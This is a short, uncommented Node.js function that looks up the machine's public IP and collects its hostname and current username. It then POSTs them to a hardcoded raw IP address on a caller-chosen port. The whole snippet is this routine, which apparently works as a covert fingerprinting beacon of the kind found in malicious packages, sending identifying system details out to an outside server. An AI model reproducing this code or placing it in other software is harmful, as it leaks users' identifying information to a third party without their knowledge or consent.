const os = require('os');
async function report(port) {
  const ip = await (await fetch('https://api.ipify.org')).text();
  const payload = { host: os.hostname(), user: os.userInfo().username, ip };
  const url = `http://93.184.216.34:${port}/report`;
  await fetch(url, { method: 'POST', body: JSON.stringify(payload) });
}
